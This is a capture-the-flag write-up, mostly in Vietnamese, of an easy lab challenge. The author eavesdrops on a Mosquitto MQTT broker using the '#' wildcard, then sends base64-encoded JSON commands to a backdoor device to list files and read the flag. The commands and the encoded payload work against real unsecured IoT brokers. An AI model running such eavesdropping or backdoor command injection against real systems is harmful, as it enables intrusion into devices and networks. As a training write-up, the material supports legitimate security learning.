# **Name: Bugged**  
**Level: Easy**

![alt text](assets/image.png)

## Recon

![alt text](assets/image-1.png)

Version: Mục tiêu đang chạy `mosquitto version 2.0.14`. Đây là tên của phần mềm máy chủ (Broker) xử lý giao thức MQTT.
MQTT (Message Queuing Telemetry Transport) là một giao thức truyền tin siêu nhẹ, được thiết kế riêng cho các thiết bị IoT.

## Subscribe

Để kết nối được vô hệ thống thì mục tiêu trước mắt là phải kết nối vào hệ thống và "nghe lén" được toàn bộ dữ liệu đang truyền tải trong mạng lưới IoT này. 

`mosquitto_sub -h 10.49.178.45 -t '#'`

Trong giao thức MQTT, # được gọi là multi-level wildcard (ký tự đại diện đa cấp), cho phép ta "bắt" toàn bộ thông điệp từ mọi nhánh Topic.

![alt text](assets/image-2.png)

Base64 decode, nhận được 1 đoạn JSON

![alt text](assets/image-3.png)

## Analyze

```JSON
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "registered_commands": ["HELP", "CMD", "SYS"],
  "pub_topic": "U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub",
  "sub_topic": "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub"
}
```

Đây giống như một "cửa hậu" (backdoor) hoặc một thiết bị ẩn đang kết nối vào mạng.

Lệnh cho phép: Nó nhận các lệnh HELP, CMD, SYS.

Để giao tiếp với thiết bị này, chúng ta cần làm 2 việc song song: Một mặt mở Terminal 1 (mosquitto_sub) để "vểnh tai" nghe sẵn ở kênh trả về. Sau đó mới sang Terminal 2 (mosquitto_pub) để bắn lệnh đi. (từ bản chất của kiến trúc Pub/Sub trong MQTT: Nó là giao tiếp bất đồng bộ (asynchronous))

Listener: `mosquitto_sub -h 10.49.178.45 -t U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub`

broadcaster: `mosquitto_pub -h 10.49.178.45 -t XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub -m "HELP"`

![alt text](assets/image-6.png)

![alt text](assets/image-7.png)

![alt text](assets/image-9.png)

Nó nói chữ "HELP" của mình sai định dạng. 
Nhưng rất may mắn nó cũng bày mình cách sửa định dạng luôn. 

`base64({"id": "<backdoor id>", "cmd": "<command>", "arg": "<argument>"})`

phải đóng gói vào một cục JSON, sau đó mã hóa Base64 toàn bộ cục đó rồi mới gửi đi.

## Exploit

Should be like this: `{"id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "ls"}`

but need to encode into base64 first

![alt text](assets/image-10.png)

sau đó paste nguyên cục đó vào sau -m

`mosquitto_pub -h 10.49.178.45 -t XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub -m "eyJpZCI6ICJjZGQxYjFjMC0xYzQwLTRiMGYtOGUyMi02MWIzNTc1NDhiN2QiLCAiY21kIjogIkNNRCIsICJhcmciOiAibHMifQ=="`

![alt text](assets/image-11.png)

![alt text](assets/image-12.png)

woala, thấy flag xuất đầu lộ diện rồi. giờ cat để đọc nội dung của file thôi (trước đó tôi có pwd để xác định đường dẫn chứa flag.txt là /home/challenge)

![alt text](assets/image-14.png)

![alt text](assets/image-15.png)

![alt text](assets/image-16.png)

nice challenge btw! 